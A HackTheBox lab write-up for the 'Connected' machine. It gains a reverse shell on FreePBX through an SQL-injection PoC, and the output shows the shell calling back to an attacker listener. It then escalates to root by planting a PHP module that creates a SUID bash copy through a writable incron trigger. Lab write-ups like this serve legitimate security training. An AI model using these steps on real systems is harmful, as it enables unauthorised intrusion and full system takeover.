# **Connected - HackTheBox Writeup**

| **Detail** | **Info** |
| --- | --- |
| Machine | Connected |
| OS | Linux (CentOS) |
| Difficulty | Easy |
| Date Solved |  |
| Link | [HTB-Connected](https://www.hackthebox.com/machines/connected) |

## Executive Summary
Connected is an easy-rated linux machine running **FreePBX 16.0.40.7**, an open-source administration dashboard built on Apache and PHP. The version number leads to **CVE-2025-57819**, an unauthenticated SQL injection vulnerability that chains into RCE through malicious cron job insertion. A reverse shell is delivered as ```asterisk``` service user, which reveals the **user flag**. Privilege escalation is possible through an abuse through a misconfigured **incron** setup. A public trigger file fires a root-executed PHP script without integrity checks. It blindly includes files from a user-writable module directory. By creating a malicious module, which contain a function that is planted with ```bin/bash``` on the filesystem, a full root shell can be granted and the **root flag** can be retrieved.

## Tools Used
- **nmap** - Network exploration and port scanning.
- **ffuf** - Subdomain enumeration.

## Reconnaissance
Full port scan with service and OS detection using **nmap**:
```bash
nmap -p- -sV -O -T4 10.129.245.100
```

```bash
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
Running (JUST GUESSING): Linux 4.X|5.X|2.6.X|3.X (97%), MikroTik RouterOS 7.X (87%)
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:6.0 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
Aggressive OS guesses: Linux 4.15 - 5.19 (97%), Linux 5.0 - 5.14 (97%), Linux 2.6.32 - 3.13 (91%), Linux 3.10 - 4.11 (91%), Linux 3.2 - 4.14 (91%), Linux 2.6.32 - 3.10 (91%), Linux 4.19 - 5.15 (91%), OpenWrt 22.03 (Linux 5.10) (90%), Linux 4.15 (88%), Linux 5.10 - 5.15 (88%)
```

The result shows that there are three ports open, which are SSH(22), HTTP(80), and SSL(443). The presence of both port 80 and 443 means there is a possibility HTTP and HTTPS might have different contents.

Mapped the ip address locally first in ```/etc/hosts```.

The web runs on a free open-source web GUI called FreePBX.
![Target Machine's Web](images/1.png)

There is not much to navigate on the site, however there are two interesting things to explore. The website has a login form on the User Control Panel and the FreePBX version is written.

## Enumeration
Attempted a directory search using ```ffuf```, but no new critical directories found.
```bash
ffuf -u http://connected.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

```bash
...
admin                   [Status: 301, Size: 235, Words: 14, Lines: 8, Duration: 217ms]
.cvs                    [Status: 403, Size: 206, Words: 15, Lines: 9, Duration: 4411ms]
.htpasswd               [Status: 403, Size: 211, Words: 15, Lines: 9, Duration: 4411ms]
.sh_history             [Status: 403, Size: 213, Words: 15, Lines: 9, Duration: 4416ms]
.listings               [Status: 403, Size: 211, Words: 15, Lines: 9, Duration: 4414ms]
.svn                    [Status: 403, Size: 206, Words: 15, Lines: 9, Duration: 4173ms]
.swf                    [Status: 403, Size: 206, Words: 15, Lines: 9, Duration: 4174ms]
.svn/entries            [Status: 403, Size: 214, Words: 15, Lines: 9, Duration: 4174ms]
cgi-bin/                [Status: 403, Size: 210, Words: 15, Lines: 9, Duration: 226ms]
index.php               [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 417ms]
robots.txt              [Status: 200, Size: 361, Words: 55, Lines: 12, Duration: 225ms]
ucp                     [Status: 301, Size: 233, Words: 14, Lines: 8, Duration: 207ms
```

Attempted to do sub-domain enumeration while ignoring the false positives with size ```229```, but no results too.
```bash
ffuf -u http://connected.htb -H "Host: FUZZ.connected.htb" -w /usr/share/wordlists/dirb/common.txt -fs 229
```

Looked up CVEs related to **FreePBX 16.0.40.7** and found **CVE-2025-57819 - Unauthenticated RCE**.

## Exploitation
**CVE-2025-57819** talks about a critical unauthenticated RCE vulnerability on Sangoma FreePBX versions 15, 16, and 17. The system has insufficiently sanitized user-supplied data, which in return allows unauthenticated access to FreePBX Administrator leading to arbitrary database manipulation and remote code execution.

Searched PoC for **CVE-2025-57819** and found a ```.py``` script from GitHub. Ran the script to gain access to the target machine.
```bash
python3 exploit.py http://connected.htb
```
```bash
[*] Listener address: 10.10.16.133:4444 (iface tun0)
[*] Confirming SQLi on http://connected.htb ...
[+] Vulnerable! DB version: 5.5.65-MariaDB
[*] Listening on 0.0.0.0:4444
[*] Injecting reverse-shell cron job ...
[+] Cron job 'jujeivtf' inserted (runs every minute).
[*] Waiting for callback (up to ~70s) ...
[+] Shell from 10.129.245.100:36342 !
[+] Removed cron job 'jujeivtf' (no repeat callbacks).
--- interactive shell (Ctrl-C to quit) ---
bash: no job control in this shell
______                   ______ ______ __   __
|  ___|                  | ___ \| ___ \\ \ / /                                                                                                                                                                                              
| |_    _ __   ___   ___ | |_/ /| |_/ / \ V /                                                                                                                                                                                               
|  _|  | '__| / _ \ / _ \|  __/ | ___ \ /   \                                                                                                                                                                                               
| |    | |   |  __/|  __/| |    | |_/ // /^\ \                                                                                                                                                                                              
\_|    |_|    \___| \___|\_|    \____/ \/   \/                                                                                                                                                                                              
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
NOTICE! You have 3 notifications! Please log into the UI to see them!                                                                                                                                                                       
Current Network Configuration
+-----------+-------------------+---------------------------+
| Interface | MAC Address       | IP Addresses              |
+-----------+-------------------+---------------------------+
| eth0      | 00:50:56:B9:7C:4D | 10.129.245.100            |
|           |                   | fe80::82bd:1bcb:a990:dd3b |
+-----------+-------------------+---------------------------+
```
```bash
[asterisk@connected ~]$ whoami
whoami
asterisk
```

Retrieved the **user flag**.
![User Flag](images/2.png)

## Privilege Escalation
Upgraded my shell privileges.
```bash
script /dev/null -c bash
```

### Enumeration on User Permissions & Privileges
With foothold as ```asterisk```, checked standard privilege escalation vectors.
```bash
find / -perm -4000 2>/dev/null
```

```bash
...
/usr/bin/su
/usr/bin/umount
/usr/bin/crontab
/usr/bin/incrontab
/usr/bin/at
/usr/bin/staprun
...
```

Investigated ```pkexec```, ```crontab```, and other methods. ```incrontab``` sticks out the most and is actually leading to something.

```incrontab``` is similar to an ordinary cronjob, however it does not trigger a command or event based on time. It runs when a certain trigger event happened.

Read what filesystems are being monitored by ```incron```.
```bash
cat /etc/incron.d/*
```
```
/var/spool/asterisk/sysadmin/vpnget IN_CLOSE_WRITE /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/intrusion_detection_stop IN_CLOSE_WRITE /etc/init.d/fail2ban stop
/var/spool/asterisk/sysadmin/update_system_cron IN_CLOSE_WRITE /usr/sbin/sysadmin_update_set_cron
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE /usr/sbin/sysadmin_portmgmt
/var/spool/asterisk/sysadmin/wanrouter_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_wanrouter_restart
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
/usr/local/asterisk/ha_trigger IN_CLOSE_WRITE /usr/sbin/sysadmin_ha
/usr/local/asterisk/incron IN_CLOSE_WRITE /usr/bin/sysadmin_manager --local $#
/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

An interesting entry to point out is
```
/usr/local/asterisk/ha_trigger IN_CLOSE_WRITE /usr/sbin/sysadmin_ha
```

When ```/usr/local/asterisk/ha_trigger``` is being written to, incron runs ```/usr/sbin/sysadmin_ha``` as root. 

Checked the permissions on that directory:
```bash
ls -la /usr/local/asterisk/
```
```
-rwxrwxrwx. 1 asterisk asterisk   0 Apr 15  2021 ha_trigger
drwxrwxrwx. 2 asterisk asterisk   6 Apr 15  2021 incron
```

```ha_trigger``` is writable by any user, including ```asterisk``` and it trigger root execution of ```sysadmin_ha```.

### Analyzing sysadmin_ha
Read the script that root executes.
```bash
cat /usr/sbin/sysadmin_ha
```
```php
<?php

if(file_exists("/var/www/html/admin/modules/freepbx_ha/license.php")) {
    include_once("/var/www/html/admin/modules/freepbx_ha/license.php");
}

$i = "/var/www/html/admin/modules/freepbx_ha/functions.inc/incron.php";
if (file_exists($i)) {
    require_once($i);
    $incron = new incron;
    $incron->rootTrigger();
}
```
This script does two things:
1. Checks if ```/var/www/html/admin/modules/freepbx_ha/license.php``` exists and includes it.
2. Checks if ```/var/www/html/admin/modules/freepbx_ha/functions.inc/incron.php``` exists. If it does, it includes it and calls ```rootTrigger()``` on an incron class instance.

It doesn't seem to have any integrity check.

### Malicious Module Injection
Create a module directory structure:
```bash
mkdir -p /var/www/html/admin/modules/freepbx_ha/functions.inc
```

Wrote the malicious php script in ```incron.php```.
```bash
cd /var/www/html/admin/modules/freepbx_ha/functions.inc/incron.php
nano incron.php
```
```php
<?php
class incron {
    public function rootTrigger() {
        copy('/bin/bash', '/tmp/bash');
        chmod('/tmp/bash', 04755);
    }
}
```

Breakdown of the malicious code:
- Defined a class name ```incron``` to match what ```system_ha``` expects.
- Function ```rootTrigger()``` defines the method that ```system_ha``` calls.
- Copy the bash binary to ```/tmp/bash```.
- Set ```chmod('/tmp/bash', 04755);```, so that when any user executes ```/tmp/bash```, it runs the file as root privilege.

Triggered the incron event.
```bash
echo "trigger" > /usr/local/asterisk/ha_trigger
```

Spawned root shell.
```bash
/tmp/bash -p
```

Checked whether exploit successfully gave root privileges.
```bash
bash-4.2# whoami
root
```

Retrieved the **root flag**.
![Root Flag](images/3.png)

## Lessons Learned
1. Never underestimate the importance of sanitizing SQL input by user. Parameterized queries or prepared statements would have prevented the injection. Eliminating the possibility of a full system take over. 
2. Be wary of setting trigger files that have access to privileged operations. The files should only be writable by root.
3. Root-executed scripts must have integrity checks and validate what they include.


## References
- [CVE-2025-57819](https://github.com/FreePBX/security-reporting/security/advisories/GHSA-m42g-xg4c-5f3h)
- [Exploit PoC for CVE-2025-57819](https://github.com/b4sh2/CVE-2025-57819-poc)
- [incron Documentation](https://github.com/ar-/incron)